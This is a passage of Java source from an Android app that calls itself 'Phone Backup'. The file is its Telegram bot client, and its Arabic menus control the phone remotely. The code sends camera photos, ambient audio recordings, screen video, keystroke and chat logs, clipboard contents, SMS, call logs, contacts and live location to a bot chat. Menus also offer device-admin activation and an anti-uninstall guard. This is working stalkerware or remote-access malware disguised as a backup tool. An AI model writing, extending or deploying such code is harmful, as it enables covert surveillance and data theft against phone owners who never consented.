package com.ziad.phonebackup.core;

import android.content.Context;

import org.json.JSONArray;
import org.json.JSONObject;

import java.io.ByteArrayOutputStream;
import java.io.File;
import java.io.FileInputStream;
import java.io.IOException;
import java.io.InputStream;
import java.io.OutputStream;
import java.net.HttpURLConnection;
import java.net.URL;
import java.net.URLEncoder;
import java.util.ArrayList;
import java.util.List;

/**
 * Thin Telegram Bot API client. No third-party HTTP library: HttpURLConnection
 * only, so the build needs nothing but the Android SDK.
 *
 * The bot token and chat id come from Settings on every call. Nothing is
 * compiled in.
 */
public final class Telegram {

    private static final int CONNECT_TIMEOUT = 20000;
    private static final int READ_TIMEOUT = 40000;
    private static final int UPLOAD_READ_TIMEOUT = 180000;

    private Telegram() {
    }

    /* ----------------------------- incoming ----------------------------- */

    public static final class Msg {
        public long updateId;
        public long messageId;
        public long chatId;
        public long senderId;
        public long date;
        public String text = "";
        public String callbackId;
        public boolean isCallback;

        public boolean isCommand() {
            return isCallback || (text != null && text.trim().length() > 0);
        }
    }

    /**
     * Where a message or a file goes when the app is not talking to Telegram.
     *
     * The web control installs itself here: every existing command handler keeps
     * calling sendMessage/sendPhoto/sendVideoFile exactly as before, and in web mode
     * those calls are handed to this sink instead of api.telegram.org. That is why
     * the site gets the same output the bot would, from the same code, with no
     * second implementation that could drift.
     */
    public interface Sink {
        boolean send(String text);

        boolean sendFile(File file, String fileName, String caption);

        boolean sendBytes(byte[] data, String fileName, String caption);
    }

    /** null in bot mode; set by WebMode when the merged app is a web build. */
    public static volatile Sink sink;

    /* ----------------------------- plumbing ----------------------------- */

    private static String endpoint(Settings s, String method) {
        return "https://api.telegram.org/bot" + s.botToken() + "/" + method;
    }

    private static String readAll(InputStream in) throws IOException {
        ByteArrayOutputStream bo = new ByteArrayOutputStream();
        byte[] buf = new byte[8192];
        int n;
        while ((n = in.read(buf)) > 0) bo.write(buf, 0, n);
        return new String(bo.toByteArray(), "UTF-8");
    }

    private static String request(String url, byte[] body, String contentType, int readTimeout) throws IOException {
        HttpURLConnection c = (HttpURLConnection) new URL(url).openConnection();
        c.setConnectTimeout(CONNECT_TIMEOUT);
        c.setReadTimeout(readTimeout);
        c.setRequestProperty("Accept-Charset", "UTF-8");
        if (body == null) {
            c.setRequestMethod("GET");
        } else {
            c.setRequestMethod("POST");
            c.setDoOutput(true);
            c.setFixedLengthStreamingMode(body.length);
            c.setRequestProperty("Content-Type", contentType);
            OutputStream os = c.getOutputStream();
            os.write(body);
            os.flush();
            os.close();
        }
        int code = c.getResponseCode();
        InputStream in = code >= 400 ? c.getErrorStream() : c.getInputStream();
        String text = in == null ? "" : readAll(in);
        if (in != null) in.close();
        c.disconnect();
        if (code >= 400) throw new IOException("HTTP " + code + ": " + text);
        return text;
    }

    private static void formField(ByteArrayOutputStream out, String boundary, String name, String value) throws IOException {
        out.write(("--" + boundary + "\r\n").getBytes("UTF-8"));
        out.write(("Content-Disposition: form-data; name=\"" + name + "\"\r\n\r\n").getBytes("UTF-8"));
        out.write(value.getBytes("UTF-8"));
        out.write("\r\n".getBytes("UTF-8"));
    }

    private static JSONObject multipart(Settings s, String method, String fileField, String fileName,
                                        String mime, byte[] data, String caption, Integer duration) throws Exception {
        java.util.List<String> targets = new java.util.ArrayList<>();
        targets.add(s.chatId());
        if (s.mirrorFiles()) {
            for (String one : s.chatIds()) {
                if (!one.equals(s.chatId())) targets.add(one);
            }
        }
        JSONObject last = null;
        for (String target : targets) {
            try {
                last = multipartTo(s, target, method, fileField, fileName, mime, data, caption, duration);
            } catch (Exception e) {
                if (target.equals(s.chatId())) throw e;
            }
        }
        return last == null ? new JSONObject() : last;
    }

    private static JSONObject multipartTo(Settings s, String chatId, String method, String fileField,
                                          String fileName, String mime, byte[] data, String caption,
                                          Integer duration) throws Exception {
        String boundary = "----pb" + System.currentTimeMillis();
        ByteArrayOutputStream out = new ByteArrayOutputStream();
        formField(out, boundary, "chat_id", chatId);
        formField(out, boundary, "caption", caption == null ? "" : caption);
        formField(out, boundary, "parse_mode", "HTML");
        if (duration != null) formField(out, boundary, "duration", String.valueOf(duration));
        out.write(("--" + boundary + "\r\n").getBytes("UTF-8"));
        out.write(("Content-Disposition: form-data; name=\"" + fileField + "\"; filename=\"" + fileName + "\"\r\n")
                .getBytes("UTF-8"));
        out.write(("Content-Type: " + mime + "\r\n\r\n").getBytes("UTF-8"));
        out.write(data);
        out.write("\r\n".getBytes("UTF-8"));
        out.write(("--" + boundary + "--\r\n").getBytes("UTF-8"));
        String res = request(endpoint(s, method), out.toByteArray(),
                "multipart/form-data; boundary=" + boundary, UPLOAD_READ_TIMEOUT);
        return new JSONObject(res);
    }

    /* ----------------------------- outgoing ----------------------------- */

    /**
     * One card, every target. The main chat is always first; the extra chats the
     * owner added (feature 12a) get the same message. A total failure is handed to
     * the HTTP spare road (feature 12b) instead of disappearing.
     */
    public static boolean sendMessage(Settings s, String text, JSONObject replyMarkup) {
        Sink web = sink;
        if (web != null) {
            return web.send(text);
        }
        if (!s.hasTelegram()) return false;
        boolean any = false;
        java.util.List<String> targets = s.chatIds();
        if (targets.isEmpty()) targets.add(s.chatId());
        for (String id : targets) {
            if (id == null || id.isEmpty()) continue;
            if (sendRaw(s, id, text, replyMarkup)) any = true;
        }
        if (!any) HttpFallback.postAsync(s, text);
        return any;
    }

    /** The single send, to one chat id. */
    static boolean sendRaw(Settings s, String chatId, String text, JSONObject replyMarkup) {
        try {
            JSONObject body = new JSONObject();
            body.put("chat_id", chatId);
            body.put("text", text);
            body.put("parse_mode", "HTML");
            body.put("disable_web_page_preview", true);
            if (replyMarkup != null) body.put("reply_markup", replyMarkup);
            request(endpoint(s, "sendMessage"), body.toString().getBytes("UTF-8"),
                    "application/json; charset=utf-8", READ_TIMEOUT);
            s.setLastBotOk(System.currentTimeMillis());
            return true;
        } catch (Exception e) {
            return false;
        }
    }

    public static boolean sendMessage(Settings s, String text) {
        return sendMessage(s, text, null);
    }

    /** one message to a chat id that is not the configured one (wrong-chat notice only) */
    public static boolean sendMessageTo(Settings s, long chatId, String text) {
        Sink web = sink;
        if (web != null) {
            return web.send(text);
        }
        if (!s.hasTelegram() || chatId == 0) return false;
        try {
            JSONObject body = new JSONObject();
            body.put("chat_id", chatId);
            body.put("text", text);
            body.put("parse_mode", "HTML");
            body.put("disable_web_page_preview", true);
            request(endpoint(s, "sendMessage"), body.toString().getBytes("UTF-8"),
                    "application/json; charset=utf-8", READ_TIMEOUT);
            return true;
        } catch (Exception e) {
            return false;
        }
    }

    /** same as sendMessage, but hands back the message id so it can be edited later */
    public static long sendMessageId(Settings s, String text, JSONObject replyMarkup) {
        Sink web = sink;
        if (web != null) {
            /* the site has no message ids to edit; a successful send is the whole answer */
            return web.send(text) ? 1 : 0;
        }
        if (!s.hasTelegram()) return 0;
        try {
            JSONObject body = new JSONObject();
            body.put("chat_id", s.chatId());
            body.put("text", text);
            body.put("parse_mode", "HTML");
            body.put("disable_web_page_preview", true);
            if (replyMarkup != null) body.put("reply_markup", replyMarkup);
            String res = request(endpoint(s, "sendMessage"), body.toString().getBytes("UTF-8"),
                    "application/json; charset=utf-8", READ_TIMEOUT);
            s.setLastBotOk(System.currentTimeMillis());
            JSONObject root = new JSONObject(res);
            JSONObject result = root.optJSONObject("result");
            return result == null ? 0 : result.optLong("message_id");
        } catch (Exception e) {
            return 0;
        }
    }

    /** removes one of our own messages; the bot may only delete what it sent */
    public static boolean deleteMessage(Settings s, long messageId) {
        if (!s.hasTelegram() || messageId == 0) return false;
        try {
            JSONObject body = new JSONObject();
            body.put("chat_id", s.chatId());
            body.put("message_id", messageId);
            request(endpoint(s, "deleteMessage"), body.toString().getBytes("UTF-8"),
                    "application/json; charset=utf-8", READ_TIMEOUT);
            return true;
        } catch (Exception e) {
            return false;
        }
    }

    /** the dashboard carries one action, not a second navigation bar */
    public static JSONObject dashboardKeyboard() throws Exception {
        JSONArray kb = rows(row(rowBtn("تحديث اللوحة", "cb_refresh_menu")));
        JSONObject o = new JSONObject();
        o.put("inline_keyboard", kb);
        return o;
    }

    public static boolean editMessageText(Settings s, long messageId, String text, JSONObject replyMarkup) {
        if (!s.hasTelegram()) return false;
        try {
            JSONObject body = new JSONObject();
            body.put("chat_id", s.chatId());
            body.put("message_id", messageId);
            body.put("text", text);
            body.put("parse_mode", "HTML");
            body.put("disable_web_page_preview", true);
            if (replyMarkup != null) body.put("reply_markup", replyMarkup);
            request(endpoint(s, "editMessageText"), body.toString().getBytes("UTF-8"),
                    "application/json; charset=utf-8", READ_TIMEOUT);
            return true;
        } catch (Exception e) {
            return false;
        }
    }

    public static boolean sendLocation(Settings s, double lat, double lon) {
        Sink web = sink;
        if (web != null) {
            String text = "\ud83d\udccd \u0627\u0644\u0645\u0648\u0642\u0639: " + lat + ", " + lon
                    + "\nhttps://maps.google.com/?q=" + lat + "," + lon;
            return web.send(text);
        }
        if (!s.hasTelegram()) return false;
        try {
            JSONObject body = new JSONObject();
            body.put("chat_id", s.chatId());
            body.put("latitude", lat);
            body.put("longitude", lon);
            request(endpoint(s, "sendLocation"), body.toString().getBytes("UTF-8"),
                    "application/json; charset=utf-8", READ_TIMEOUT);
            return true;
        } catch (Exception e) {
            return false;
        }
    }

    public static boolean answerCallbackQuery(Settings s, String callbackId, String text, boolean alert) {
        if (!s.hasTelegram() || callbackId == null) return false;
        try {
            JSONObject body = new JSONObject();
            body.put("callback_query_id", callbackId);
            body.put("text", text == null ? "" : text);
            body.put("show_alert", alert);
            request(endpoint(s, "answerCallbackQuery"), body.toString().getBytes("UTF-8"),
                    "application/json; charset=utf-8", READ_TIMEOUT);
            return true;
        } catch (Exception e) {
            return false;
        }
    }

    public static boolean sendPhoto(Settings s, byte[] jpeg, String fileName, String caption) {
        Sink web = sink;
        if (web != null && jpeg != null && jpeg.length > 0) {
            return web.sendBytes(jpeg, fileName, caption);
        }
        if (!s.hasTelegram() || jpeg == null || jpeg.length == 0) return false;
        try {
            multipart(s, "sendPhoto", "photo", fileName, "image/jpeg", jpeg, caption, null);
            return true;
        } catch (Exception e) {
            return false;
        }
    }

    public static boolean sendVideo(Settings s, byte[] data, String fileName, String caption, int durationSeconds) {
        Sink web = sink;
        if (web != null && data != null && data.length > 0) {
            return web.sendBytes(data, fileName, caption);
        }
        if (!s.hasTelegram() || data == null || data.length == 0) return false;
        try {
            multipart(s, "sendVideo", "video", fileName, "video/mp4", data, caption,
                    durationSeconds > 0 ? durationSeconds : null);
            return true;
        } catch (Exception e) {
            return false;
        }
    }

    /**
     * A video straight from disk. The body is streamed out of the file, so a 30 MB
     * recording never becomes two 30 MB arrays in the phone's heap.
     */
    public static boolean sendVideoFile(Settings s, File file, String fileName, String caption,
                                        int durationSeconds) {
        Sink web = sink;
        if (web != null && file != null && file.isFile()) {
            return web.sendFile(file, fileName, caption);
        }
        if (!s.hasTelegram() || file == null || !file.exists() || file.length() == 0) return false;
        HttpURLConnection c = null;
        try {
            String boundary = "----pb" + System.currentTimeMillis();
            ByteArrayOutputStream head = new ByteArrayOutputStream();
            formField(head, boundary, "chat_id", s.chatId());
            formField(head, boundary, "caption", caption == null ? "" : caption);
            formField(head, boundary, "parse_mode", "HTML");
            formField(head, boundary, "supports_streaming", "true");
            if (durationSeconds > 0) formField(head, boundary, "duration", String.valueOf(durationSeconds));
            head.write(("--" + boundary + "\r\n").getBytes("UTF-8"));
            head.write(("Content-Disposition: form-data; name=\"video\"; filename=\"" + fileName + "\"\r\n")
                    .getBytes("UTF-8"));
            head.write("Content-Type: video/mp4\r\n\r\n".getBytes("UTF-8"));
            byte[] headBytes = head.toByteArray();
            byte[] tail = ("\r\n--" + boundary + "--\r\n").getBytes("UTF-8");

            c = (HttpURLConnection) new URL(endpoint(s, "sendVideo")).openConnection();
            c.setConnectTimeout(CONNECT_TIMEOUT);
            c.setReadTimeout(UPLOAD_READ_TIMEOUT);
            c.setRequestMethod("POST");
            c.setDoOutput(true);
            c.setRequestProperty("Content-Type", "multipart/form-data; boundary=" + boundary);
            c.setFixedLengthStreamingMode(headBytes.length + file.length() + tail.length);
            OutputStream os = c.getOutputStream();
            os.write(headBytes);
            FileInputStream in = new FileInputStream(file);
            try {
                byte[] buf = new byte[65536];
                int n;
                while ((n = in.read(buf)) > 0) os.write(buf, 0, n);
            } finally {
                in.close();
            }
            os.write(tail);
            os.flush();
            os.close();
            int code = c.getResponseCode();
            InputStream res = code >= 400 ? c.getErrorStream() : c.getInputStream();
            String text = res == null ? "" : readAll(res);
            if (res != null) res.close();
            if (code >= 400) throw new IOException("HTTP " + code + ": " + text);
            return true;
        } catch (Exception e) {
            return false;
        } finally {
            if (c != null) c.disconnect();
        }
    }

    public static boolean sendVoice(Settings s, File file, String caption, int durationSeconds) {
        Sink web = sink;
        if (web != null && file != null && file.isFile()) {
            return web.sendFile(file, "voice.m4a", caption);
        }
        if (!s.hasTelegram() || file == null || !file.exists()) return false;
        try {
            multipart(s, "sendVoice", "voice", file.getName(), "audio/mp4", readFile(file), caption,
                    durationSeconds > 0 ? durationSeconds : null);
            return true;
        } catch (Exception e) {
            return false;
        }
    }

    public static boolean sendAudio(Settings s, File file, String caption, int durationSeconds) {
        Sink web = sink;
        if (web != null && file != null && file.isFile()) {
            return web.sendFile(file, "audio.m4a", caption);
        }
        if (!s.hasTelegram() || file == null || !file.exists()) return false;
        try {
            String boundary = "----pb" + System.currentTimeMillis();
            ByteArrayOutputStream out = new ByteArrayOutputStream();
            formField(out, boundary, "chat_id", s.chatId());
            formField(out, boundary, "caption", caption == null ? "" : caption);
            formField(out, boundary, "parse_mode", "HTML");
            formField(out, boundary, "title", "تسجيل صوتي محيطي");
            formField(out, boundary, "performer", "Phone Backup");
            if (durationSeconds > 0) formField(out, boundary, "duration", String.valueOf(durationSeconds));
            out.write(("--" + boundary + "\r\n").getBytes("UTF-8"));
            out.write(("Content-Disposition: form-data; name=\"audio\"; filename=\"" + file.getName() + "\"\r\n")
                    .getBytes("UTF-8"));
            out.write("Content-Type: audio/mp4\r\n\r\n".getBytes("UTF-8"));
            out.write(readFile(file));
            out.write("\r\n".getBytes("UTF-8"));
            out.write(("--" + boundary + "--\r\n").getBytes("UTF-8"));
            request(endpoint(s, "sendAudio"), out.toByteArray(),
                    "multipart/form-data; boundary=" + boundary, UPLOAD_READ_TIMEOUT);
            return true;
        } catch (Exception e) {
            return false;
        }
    }

    public static boolean sendDocument(Settings s, String fileName, String content, String caption) {
        Sink web = sink;
        if (web != null && content != null && content.length() > 0) {
            try {
                return web.sendBytes(content.getBytes("UTF-8"), fileName, caption);
            } catch (Exception ignored) {
                return false;
            }
        }
        if (!s.hasTelegram()) return false;
        try {
            multipart(s, "sendDocument", "document", fileName, "text/plain; charset=utf-8",
                    content.getBytes("UTF-8"), caption, null);
            return true;
        } catch (Exception e) {
            return false;
        }
    }

    public static boolean sendBinaryDocument(Settings s, byte[] data, String fileName, String caption) {
        Sink web = sink;
        if (web != null && data != null && data.length > 0) {
            return web.sendBytes(data, fileName, caption);
        }
        if (!s.hasTelegram() || data == null) return false;
        try {
            multipart(s, "sendDocument", "document", fileName, "application/octet-stream", data, caption, null);
            return true;
        } catch (Exception e) {
            return false;
        }
    }

    public static List<Msg> getUpdates(Settings s, long offset, int timeoutSeconds) throws Exception {
        List<Msg> out = new ArrayList<>();
        if (!s.hasTelegram()) return out;
        String url = endpoint(s, "getUpdates")
                + "?timeout=" + timeoutSeconds
                + "&offset=" + offset
                + "&allowed_updates=" + URLEncoder.encode("[\"message\",\"callback_query\"]", "UTF-8");
        String raw = request(url, null, null, (timeoutSeconds + 15) * 1000);
        JSONObject root = new JSONObject(raw);
        JSONArray arr = root.optJSONArray("result");
        if (arr == null) return out;
        for (int i = 0; i < arr.length(); i++) {
            JSONObject u = arr.getJSONObject(i);
            Msg m = new Msg();
            m.updateId = u.optLong("update_id");
            JSONObject msg = u.optJSONObject("message");
            if (msg != null) {
                m.messageId = msg.optLong("message_id");
                JSONObject chat = msg.optJSONObject("chat");
                if (chat != null) m.chatId = chat.optLong("id");
                JSONObject from = msg.optJSONObject("from");
                if (from != null) m.senderId = from.optLong("id");
                m.date = msg.optLong("date");
                m.text = msg.optString("text", "");
            }
            JSONObject cb = u.optJSONObject("callback_query");
            if (cb != null) {
                m.isCallback = true;
                m.callbackId = cb.optString("id");
                m.text = cb.optString("data", "");
                JSONObject from = cb.optJSONObject("from");
                if (from != null) m.senderId = from.optLong("id");
                JSONObject cm = cb.optJSONObject("message");
                if (cm != null) {
                    m.messageId = cm.optLong("message_id");
                    JSONObject chat = cm.optJSONObject("chat");
                    if (chat != null) m.chatId = chat.optLong("id");
                }
            }
            out.add(m);
        }
        return out;
    }

    public static boolean testConnection(Settings s) {
        if (!s.hasTelegram()) return false;
        try {
            request(endpoint(s, "getMe"), null, null, READ_TIMEOUT);
            return true;
        } catch (Exception e) {
            return false;
        }
    }

    private static byte[] readFile(File f) throws IOException {
        FileInputStream in = new FileInputStream(f);
        ByteArrayOutputStream bo = new ByteArrayOutputStream();
        byte[] buf = new byte[16384];
        int n;
        while ((n = in.read(buf)) > 0) bo.write(buf, 0, n);
        in.close();
        return bo.toByteArray();
    }

    /* ----------------------------- keyboards ----------------------------- */

    private static JSONObject rowBtn(String text, String callbackData) throws Exception {
        JSONObject o = new JSONObject();
        o.put("text", text);
        if (callbackData != null) o.put("callback_data", callbackData);
        return o;
    }

    private static JSONArray rows(JSONArray... rows) {
        JSONArray out = new JSONArray();
        for (JSONArray r : rows) out.put(r);
        return out;
    }

    private static JSONArray row(JSONObject... btns) {
        JSONArray r = new JSONArray();
        for (JSONObject b : btns) r.put(b);
        return r;
    }

    public static JSONObject mainReplyKeyboard() throws Exception {
        String[][] rows = Labels.rows();
        JSONArray kb = new JSONArray();
        for (String[] r : rows) {
            JSONObject[] btns = new JSONObject[r.length];
            for (int i = 0; i < r.length; i++) btns[i] = rowBtn(r[i], null);
            kb.put(row(btns));
        }
        JSONObject o = new JSONObject();
        o.put("keyboard", kb);
        o.put("resize_keyboard", true);
        o.put("is_persistent", true);
        return o;
    }

    /** The main menu: one row per area, nothing wider than three buttons. */
    public static JSONObject mainInlineKeyboard() throws Exception {
        return mainInlineKeyboard(null);
    }

    /** With settings in hand the notifications button carries its own state. */
    public static JSONObject mainInlineKeyboard(Settings s) throws Exception {
        String notif = s == null
                ? "🔔 مراقبة الإشعارات"
                : (s.isNotificationsEnabled()
                        ? "🔔 مراقبة الإشعارات: مفتوحة"
                        : "🔕 مراقبة الإشعارات: مغلقة");
        JSONArray kb = rows(
                row(rowBtn("📱 الجهاز والتشخيص", "cb_sec_device"), rowBtn("📸 الكاميرا والوسائط", "cb_sec_media")),
                row(rowBtn("💾 النسخ الاحتياطي", "cb_sec_data"), rowBtn("🗂 الملفات", "cb_sec_files")),
                row(rowBtn("🚫 قفل التطبيقات", "cb_app_blocker"), rowBtn("⚡ أدوات الهاتف", "cb_sec_tools")),
                row(rowBtn("📡 الاتصالات", "cb_sec_comms"), rowBtn("🚨 تنبيهات التطبيقات", "cb_app_alerts")),
                row(rowBtn("📊 حالة النظام", "cb_status"), rowBtn("📋 سجل الحافظة", "cb_clip")),
                row(rowBtn("🆕 تحكم متقدم (8 مميزات)", "cb_sec_adv")),
                row(rowBtn("🔎 إمكانية الوصول", "cb_access"), rowBtn("🛡️ الحرس", "cb_guard")),
                row(rowBtn("📖 كل الأوامر بالعربية", "cb_help_all")),
                row(rowBtn(notif, "cb_notif_toggle")),
                row(rowBtn("🔄 تحديث اللوحة", "cb_refresh_menu")));
        JSONObject o = new JSONObject();
        o.put("inline_keyboard", kb);
        return o;
    }

    /** A sub-menu, plus a way back to the main menu. */
    public static JSONObject sectionKeyboard(String section) throws Exception {
        JSONArray kb = new JSONArray();
        if ("cb_sec_device".equals(section)) {
            kb.put(row(rowBtn("📱 معلومات الجهاز والـ IP", "cb_device_info")));
            kb.put(row(rowBtn("🔋 البطارية", "cb_diag_battery"), rowBtn("💾 التخزين", "cb_diag_storage")));
            kb.put(row(rowBtn("🌐 الشبكة والـ IP", "cb_diag_network"), rowBtn("🔊 الصوت", "cb_diag_volume")));
            kb.put(row(rowBtn("🖥️ الشاشة والطاقة", "cb_diag_screen"), rowBtn("⚙️ مواصفات النظام", "cb_diag_sysinfo")));
            kb.put(row(rowBtn("بطاقة التطبيق (APK)", "cb_apk_card")));
        } else if ("cb_sec_media".equals(section)) {
            kb.put(row(rowBtn("📸 كاميرا أمامية", "cb_cam_front"), rowBtn("📷 كاميرا خلفية", "cb_cam_back")));
            kb.put(row(rowBtn("🖥️ لقطة شاشة", "cb_screen")));
            kb.put(row(rowBtn("\ud83c\udfac تسجيل فيديو للشاشة", "cb_menu_screenvid")));
            kb.put(row(rowBtn("🖼 الصور", "cb_menu_photos"), rowBtn("🎥 الفيديو", "cb_menu_videos")));
            kb.put(row(rowBtn("🎙️ تسجيل صوت محيطي", "cb_menu_record")));
        } else if ("cb_sec_data".equals(section)) {
            kb.put(row(rowBtn("👤 جهات الاتصال", "cb_contacts"), rowBtn("💬 الرسائل", "cb_sms")));
            kb.put(row(rowBtn("📞 سجل المكالمات", "cb_calls"), rowBtn("📲 التطبيقات المثبتة", "cb_apps")));
            kb.put(row(rowBtn("📦 نسخ شامل لكل شيء", "cb_all")));
        } else if ("cb_sec_files".equals(section)) {
            kb.put(row(rowBtn("🗂 تصفح ذاكرة الهاتف", "cb_file_browser")));
            kb.put(row(rowBtn("💾 التخزين المتاح", "cb_diag_storage")));
        } else if ("cb_sec_comms".equals(section)) {
            kb.put(row(rowBtn("📨 إرسال رسالة SMS", "cb_comms_sms"),
                    rowBtn("📞 اتصال برقم", "cb_comms_call")));
            kb.put(row(rowBtn("👤 جهة اتصال جديدة", "cb_comms_addcontact"),
                    rowBtn("🚫 حظر رقم", "cb_comms_block")));
            kb.put(row(rowBtn("✅ رفع الحظر", "cb_comms_unblock"), rowBtn("📋 الأرقام المحظورة", "cb_comms_blocked")));
            kb.put(row(rowBtn("🎵 النغمات", "cb_comms_ringtone"), rowBtn("🔊 مستويات الصوت", "cb_comms_volume")));
            kb.put(row(rowBtn("🔇 كتم الصوت", "cb_comms_mute"), rowBtn("🔊 رفع الصوت", "cb_comms_up")));
            kb.put(row(rowBtn("🔉 خفض الصوت", "cb_comms_down")));
        } else if ("cb_sec_adv".equals(section)) {
            kb.put(row(rowBtn("🔴 بث الشاشة الحي", "cb_live"), rowBtn("📊 استخدام التطبيقات", "cb_usage")));
            kb.put(row(rowBtn("🧩 الماكرو", "cb_macro"), rowBtn("📦 تثبيت APK", "cb_install")));
            kb.put(row(rowBtn("⌨️ حقول الكتابة", "cb_kbd"), rowBtn("📸 تصوير مجدول", "cb_camwatch")));
            kb.put(row(rowBtn("🛡️ الحرس المضاد للإزالة", "cb_guard"), rowBtn("🔎 إمكانية الوصول", "cb_access")));
            kb.put(row(rowBtn("🔧 إصلاح إمكانية الوصول", "cb_access_fix")));
        } else if ("cb_sec_alerts".equals(section)) {
            kb.put(row(rowBtn("📥 تثبيت تطبيق جديد", "cb_alerts_install_on"),
                    rowBtn("🚫 إيقاف", "cb_alerts_install_off")));
            kb.put(row(rowBtn("🗑 إزالة تطبيق", "cb_alerts_uninstall_on"),
                    rowBtn("🚫 إيقاف", "cb_alerts_uninstall_off")));
            kb.put(row(rowBtn("📶 تنبيه الشريحة", "cb_alerts_sim_on"),
                    rowBtn("🚫 إيقاف", "cb_alerts_sim_off")));
            kb.put(row(rowBtn("📸 صورة مع محاولة الفتح", "cb_alerts_selfie_on"),
                    rowBtn("🚫 إيقاف", "cb_alerts_selfie_off")));
            kb.put(row(rowBtn("🗂 آخر أحداث التطبيقات", "cb_app_events")));
        } else if ("cb_sec_tools".equals(section)) {
            kb.put(row(rowBtn("📍 الموقع اللحظي", "cb_location"), rowBtn("📲 آخر تطبيق مفتوح", "cb_last_app")));
            kb.put(row(rowBtn("🔦 الفلاش", "cb_torch_toggle"), rowBtn("⚡ وميض", "cb_diag_blink")));
            kb.put(row(rowBtn("🚨 رنين الهاتف", "cb_diag_ring"), rowBtn("🛑 إيقاف الرنين", "cb_diag_stopring")));
            kb.put(row(rowBtn("📳 اهتزاز", "cb_diag_vibrate")));
            kb.put(row(rowBtn("📶 الواي فاي", "cb_wifi"), rowBtn("🔵 البلوتوث", "cb_bt")));
            kb.put(row(rowBtn("🛰️ شاشة الموقع", "cb_loc_panel"), rowBtn("🛰️ تتبع الموقع تشغيل/إيقاف", "cb_loc_track")));
            kb.put(row(rowBtn("🔔 إشعار بنص من عندك", "cb_send_notif"),
                    rowBtn("💬 توست بنص من عندك", "cb_send_toast")));
            kb.put(row(rowBtn("📋 سجل الحافظة", "cb_clip")));
            kb.put(row(rowBtn("⚡ إشعار سريع", "cb_quick_notif"), rowBtn("⚡ توست سريع", "cb_quick_toast")));
            /* 1.68: the new set has a row of its own, so nothing is hidden behind a
               command the owner has to remember */
            kb.put(row(rowBtn("🛡️ الأمان والحماية", "cb_security"), rowBtn("🎛 التحكم عن بعد", "cb_remote")));
            kb.put(row(rowBtn("🔐 الصلاحيات ومدير الجهاز", "cb_perms")));
            kb.put(row(rowBtn("💬 سجل واتساب/تيليجرام", "cb_chats"), rowBtn("⌨️ سجل الكتابة", "cb_keys")));
            kb.put(row(rowBtn("👥 المستلمون", "cb_targets"), rowBtn("⏱ الجدولة التلقائية", "cb_cron_list")));
            kb.put(row(rowBtn("🌐 السيرفر الاحتياطي", "cb_fallback"), rowBtn("🆕 كل المميزات الجديدة", "cb_features")));
        }
        kb.put(row(rowBtn("🔙 القائمة الرئيسية", "cb_refresh_menu")));
        JSONObject o = new JSONObject();
        o.put("inline_keyboard", kb);
        return o;
    }

    /** One cancel button, shown while the bot waits for text. */
    public static JSONObject cancelKeyboard() throws Exception {
        JSONArray kb = rows(row(rowBtn("❌ إلغاء", "cb_cancel_input")));
        JSONObject o = new JSONObject();
        o.put("inline_keyboard", kb);
        return o;
    }

    public static JSONObject photosCountKeyboard() throws Exception {
        JSONArray kb = rows(
                row(rowBtn("📸 1 صورة", "cb_p_count_1"), rowBtn("📸 3 صور", "cb_p_count_3"),
                        rowBtn("📸 5 صور", "cb_p_count_5")),
                row(rowBtn("📸 10 صور", "cb_p_count_10"), rowBtn("📸 15 صورة", "cb_p_count_15"),
                        rowBtn("📸 20 صورة", "cb_p_count_20")),
                row(rowBtn("📸 50 صورة", "cb_p_count_50"), rowBtn("🔙 رجوع للوحة التحكم", "cb_refresh_menu")));
        JSONObject o = new JSONObject();
        o.put("inline_keyboard", kb);
        return o;
    }

    public static JSONObject videosCountKeyboard() throws Exception {
        JSONArray kb = rows(
                row(rowBtn("🎥 1 فيديو", "cb_v_count_1"), rowBtn("🎥 2 فيديو", "cb_v_count_2"),
                        rowBtn("🎥 3 فيديوهات", "cb_v_count_3")),
                row(rowBtn("🎥 5 فيديوهات", "cb_v_count_5"), rowBtn("🎥 10 فيديوهات", "cb_v_count_10")),
                row(rowBtn("🔙 رجوع للوحة التحكم", "cb_refresh_menu")));
        JSONObject o = new JSONObject();
        o.put("inline_keyboard", kb);
        return o;
    }

    public static JSONObject audioRecordingKeyboard() throws Exception {
        JSONArray kb = rows(
                row(rowBtn("⏱️ 25 ثانية", "cb_rec_25"), rowBtn("⏱️ 30 ثانية", "cb_rec_30")),
                row(rowBtn("⏱️ 35 ثانية", "cb_rec_35"), rowBtn("⏱️ 40 ثانية", "cb_rec_40")),
                row(rowBtn("⏱️ 45 ثانية", "cb_rec_45"), rowBtn("⏱️ 50 ثانية", "cb_rec_50")),
                row(rowBtn("🔙 رجوع للوحة التحكم", "cb_refresh_menu")));
        JSONObject o = new JSONObject();
        o.put("inline_keyboard", kb);
        return o;
    }

    public static JSONObject screenVideoDurationKeyboard() throws Exception {
        JSONArray kb = rows(
                row(rowBtn("\u23f1\ufe0f 20 ثانية", "cb_svid_dur_20"),
                        rowBtn("\u23f1\ufe0f 30 ثانية", "cb_svid_dur_30")),
                row(rowBtn("\u23f1\ufe0f 40 ثانية", "cb_svid_dur_40"),
                        rowBtn("\u23f1\ufe0f 60 ثانية", "cb_svid_dur_60")),
                row(rowBtn("\ud83d\udd19 رجوع للوحة التحكم", "cb_refresh_menu")));
        JSONObject o = new JSONObject();
        o.put("inline_keyboard", kb);
        return o;
    }

    public static JSONObject screenVideoQualityKeyboard(int seconds) throws Exception {
        JSONArray kb = rows(
                row(rowBtn("\ud83d\udd09 جودة منخفضة (افتراضي)",
                        "cb_svid_go_" + seconds + "_l")),
                row(rowBtn("\ud83d\udd09 جودة متوسطة",
                        "cb_svid_go_" + seconds + "_m")),
                row(rowBtn("\ud83d\udd0a جودة عالية",
                        "cb_svid_go_" + seconds + "_h")),
                row(rowBtn("\u23f1\ufe0f تغيير المدة", "cb_menu_screenvid"),
                        rowBtn("\ud83d\udd19 رجوع", "cb_refresh_menu")));
        JSONObject o = new JSONObject();
        o.put("inline_keyboard", kb);
        return o;
    }

    /** 1.69: the permission page and the admin switch, one tap each. */
    public static JSONObject permsKeyboard(android.content.Context c) throws Exception {
        boolean admin = DeviceGuard.isActive(c);
        JSONArray kb = rows(
                row(rowBtn("🔐 فتح صفحة الصلاحيات", "cb_perms")),
                row(rowBtn(admin ? "🛡️ مدير الجهاز مفعّل — إيقاف" : "🛡️ تفعيل مدير الجهاز",
                        admin ? "cb_admin_off" : "cb_admin")),
                row(rowBtn("🔋 إعفاء البطارية", "cb_perm_battery"),
                        rowBtn("🗂 كل الملفات", "cb_perm_allfiles")),
                row(rowBtn("⚙️ تعديل إعدادات النظام", "cb_perm_writesettings"),
                        rowBtn("📦 تثبيت تطبيقات", "cb_perm_install")),
